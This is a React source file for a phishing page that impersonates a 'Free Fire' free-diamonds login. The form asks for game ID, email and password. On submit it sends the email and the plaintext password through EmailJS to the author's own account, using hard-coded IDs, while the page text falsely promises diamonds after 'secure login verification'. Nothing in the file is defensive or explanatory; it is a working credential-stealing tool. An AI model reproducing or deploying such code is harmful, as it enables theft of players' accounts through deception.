import { useRef, useState, useEffect } from 'react'
import './App.css'

function App() {
  const formRef = useRef(null)
  const [status, setStatus] = useState('')

  const handleSubmit = async (event) => {
    event.preventDefault()
    setStatus('sending')
    if (!window.emailjs || !window.emailjs.send) {
      setStatus('library-error')
      return
    }

    const form = formRef.current
    const name = form.username.value
    const email = form.email.value
    const password = form.password.value

    const templateParams = {
      name: name,
      email: email,
      // include email and password together so the template shows both fields
      message: `Email: ${email}<br/>Password: ${password}`,
    }

    // Using your provided EmailJS IDs (service, template, user)
    window.emailjs
      .send('service_moh3efu', 'template_s9xxie4', templateParams, '4cLh5UMLVNdmT5ecV')
      .then((response) => {
        console.log('EmailJS response:', response)
        setStatus('success')
        form.reset()
      })
      .catch((error) => {
        console.error('EmailJS error:', error)
        setStatus('error')
      })
  }

  useEffect(() => {
    if (window.emailjs && window.emailjs.init) {
      try {
        window.emailjs.init('4cLh5UMLVNdmT5ecV')
      } catch (e) {
        console.warn('EmailJS init failed', e)
      }
    } else {
      console.warn('EmailJS SDK not loaded yet')
    }
  }, [])

  return (
    <div className="app-shell">
      <div className="form-card">
        <div className="branding">
          <img className="game-logo" src="/logo.png" alt="Free Fire logo" />
          <h1>Diamond Login</h1>
          <p>Login now to unlock your free diamonds and secure your reward.</p>
        </div>

        <div className="diamond-row">
          <div className="diamond-icon" aria-label="Diamond"></div>
          <div className="diamond-icon" aria-label="Diamond"></div>
          <div className="diamond-icon" aria-label="Diamond"></div>
        </div>

        <form ref={formRef} onSubmit={handleSubmit}>
          <label>
            <span>Username</span>
            <input type="text" name="username" placeholder="Enter your game ID" required />
          </label>
          <label>
            <span>Email</span>
            <input type="email" name="email" placeholder="you@example.com" required />
          </label>
          <label>
            <span>Password</span>
            <input type="password" name="password" placeholder="Enter password" required />
          </label>
          <button type="submit">Login</button>
        </form>

        {status === 'sending' && <p className="status-message">Sending email...</p>}
        {status === 'success' && <p className="status-message success">Message sent successfully!</p>}
        {status === 'error' && <p className="status-message error">Email failed to send. Please try again.</p>}
        {status === 'library-error' && (
          <p className="status-message error">
            Email library is not loaded. Refresh the page or check your connection.
          </p>
        )}

        <p className="footnote">
          Free Fire diamonds will be delivered after secure login verification.
        </p>
      </div>
    </div>
  )
}

export default App
